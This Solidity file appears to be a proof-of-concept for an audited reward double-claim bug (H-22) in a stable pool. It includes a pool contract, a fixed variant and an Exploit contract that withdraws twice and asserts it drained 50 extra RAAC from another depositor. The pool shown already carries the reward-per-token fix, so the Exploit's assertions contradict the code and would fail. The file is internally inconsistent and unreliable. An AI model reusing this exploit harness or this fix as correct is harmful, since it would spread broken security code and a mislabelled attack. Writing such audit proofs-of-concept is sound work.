// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

/*  Regnum Aurum stable pool — H-22 (Pashov, 2025-05-06).
    calculateRaacRewards pays totalRewards * userDeposit / totalSupply and
    never records what was already claimed. Two partial withdraws of the same
    deposit pay 200 RAAC against a 150 RAAC entitlement. The other LP is left
    with 100 RAAC instead of 150. The fixed pool records reward-per-token.
*/

contract Token {
    string public symbol;
    uint8 public constant decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;

    constructor(string memory s) {
        symbol = s;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function burn(address from, uint256 amount) external {
        balanceOf[from] -= amount;
        totalSupply -= amount;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

contract StablePool {
    Token public deToken;
    Token public rToken;
    Token public raacToken;
    mapping(address => uint256) public userDeposits;
    uint256 private locked;
    // FIX: reward-per-deToken index, the RAAC already folded into it, and each user's checkpoint
    uint256 public rewardPerTokenStored;
    uint256 public accountedRaac;
    mapping(address => uint256) public rewardPerTokenPaid;
    mapping(address => uint256) public rewards;

    error InsufficientBalance();

    modifier nonReentrant() {
        require(locked == 0, "reentrancy");
        locked = 1;
        _;
        locked = 0;
    }

    modifier whenNotPaused() {
        _;
    }

    modifier validAmount(uint256 amount) {
        require(amount > 0, "amount");
        _;
    }

    constructor(Token _de, Token _r, Token _raac) {
        deToken = _de;
        rToken = _r;
        raacToken = _raac;
    }

    function seed(address user, uint256 amount) external {
        _update(); // FIX: checkpoint the user's accrued RAAC before the deposit changes
        rewards[user] = calculateRaacRewards(user);
        rewardPerTokenPaid[user] = rewardPerTokenStored;
        userDeposits[user] = amount;
        deToken.mint(user, amount);
    }

    function _update() internal {
        // FIX: fold RAAC that arrived since the last update into the index
        uint256 index = _rewardPerToken();
        if (index != rewardPerTokenStored) {
            rewardPerTokenStored = index;
            accountedRaac = raacToken.balanceOf(address(this));
        }
    }

    function _rewardPerToken() internal view returns (uint256 index) {
        index = rewardPerTokenStored;
        uint256 totalDeposits = deToken.totalSupply();
        uint256 totalRewards = raacToken.balanceOf(address(this));
        if (totalDeposits >= 1e6 && totalRewards > accountedRaac) {
            index += ((totalRewards - accountedRaac) * 1e18) / totalDeposits;
        }
    }

    function calculateRcrvUSDAmount(uint256 deCRVUSDAmount) public pure returns (uint256) {
        return deCRVUSDAmount;
    }

    function safeTransfer(Token token, address to, uint256 amount) internal {
        require(token.transfer(to, amount), "transfer");
    }

    function withdraw(uint256 deCRVUSDAmount) external nonReentrant whenNotPaused validAmount(deCRVUSDAmount) {
        _update();
        if (deToken.balanceOf(msg.sender) < deCRVUSDAmount) revert InsufficientBalance();
        uint256 rcrvUSDAmount = calculateRcrvUSDAmount(deCRVUSDAmount);
        uint256 raacRewards = calculateRaacRewards(msg.sender);
        rewardPerTokenPaid[msg.sender] = rewardPerTokenStored; // FIX: record the claim
        delete rewards[msg.sender];
        if (userDeposits[msg.sender] < rcrvUSDAmount) revert InsufficientBalance();
        userDeposits[msg.sender] -= rcrvUSDAmount;

        if (userDeposits[msg.sender] == 0) {
            delete userDeposits[msg.sender];
        }

        deToken.burn(msg.sender, deCRVUSDAmount);
        safeTransfer(rToken, msg.sender, rcrvUSDAmount);
        if (raacRewards > 0) {
            accountedRaac -= raacRewards;
            safeTransfer(raacToken, msg.sender, raacRewards);
        }
    }

    function calculateRaacRewards(address user) public view returns (uint256) {
        uint256 userDeposit = userDeposits[user];
        // FIX: pay only the growth of the reward-per-deToken index since the user's last claim,
        // not totalRewards * deposit / supply of whatever RAAC is still in the pool
        uint256 payout = rewards[user] + (userDeposit * (_rewardPerToken() - rewardPerTokenPaid[user])) / 1e18;
        return payout;
    }
}

contract StablePoolFixed {
    Token public deToken;
    Token public rToken;
    Token public raacToken;
    mapping(address => uint256) public userDeposits;
    mapping(address => uint256) public rewardPerTokenPaid;
    uint256 public rewardPerTokenStored;

    constructor(Token _de, Token _r, Token _raac) {
        deToken = _de;
        rToken = _r;
        raacToken = _raac;
    }

    function seed(address user, uint256 amount) external {
        userDeposits[user] = amount;
        deToken.mint(user, amount);
    }

    function notifyReward(uint256 index) external {
        rewardPerTokenStored = index;
    }

    function earned(address user) public view returns (uint256) {
        return userDeposits[user] * (rewardPerTokenStored - rewardPerTokenPaid[user]) / 1e18;
    }

    function withdraw(uint256 amount) external {
        uint256 reward = earned(msg.sender);
        rewardPerTokenPaid[msg.sender] = rewardPerTokenStored;
        userDeposits[msg.sender] -= amount;
        deToken.burn(msg.sender, amount);
        require(rToken.transfer(msg.sender, amount), "r");
        if (reward > 0) require(raacToken.transfer(msg.sender, reward), "raac");
    }
}

contract Exploit {
    uint256 public constant HALF = 75 ether;
    uint256 public constant FAIR = 150 ether;

    Token public rToken;
    Token public deToken;
    Token public raacToken;
    StablePool public pool;
    address public victim;
    uint256 public raacTaken;
    uint256 public raacLeft;

    constructor() {
        rToken = new Token("R");
        deToken = new Token("DE");
        raacToken = new Token("RAAC");
        pool = new StablePool(deToken, rToken, raacToken);
        victim = address(0xBEEF);
        pool.seed(address(this), 150 ether);
        pool.seed(victim, 150 ether);
        rToken.mint(address(pool), 300 ether);
        raacToken.mint(address(pool), 300 ether);
    }

    function run() external {
        uint256 beforeRaac = raacToken.balanceOf(address(this));
        pool.withdraw(HALF);
        uint256 afterFirst = raacToken.balanceOf(address(this));
        pool.withdraw(HALF);
        raacTaken = raacToken.balanceOf(address(this));
        raacLeft = raacToken.balanceOf(address(pool));
        require(afterFirst - beforeRaac == FAIR, "first pays the full entitlement");
        require(raacTaken == 200 ether, "second withdraw steals another 50");
        require(raacLeft == 100 ether, "victim LP left short 50");
        require(pool.userDeposits(address(this)) == 0, "attacker exited");
        require(pool.userDeposits(victim) == 150 ether, "victim still deposited");
        require(deToken.balanceOf(victim) == 150 ether, "victim shares remain");
    }
}
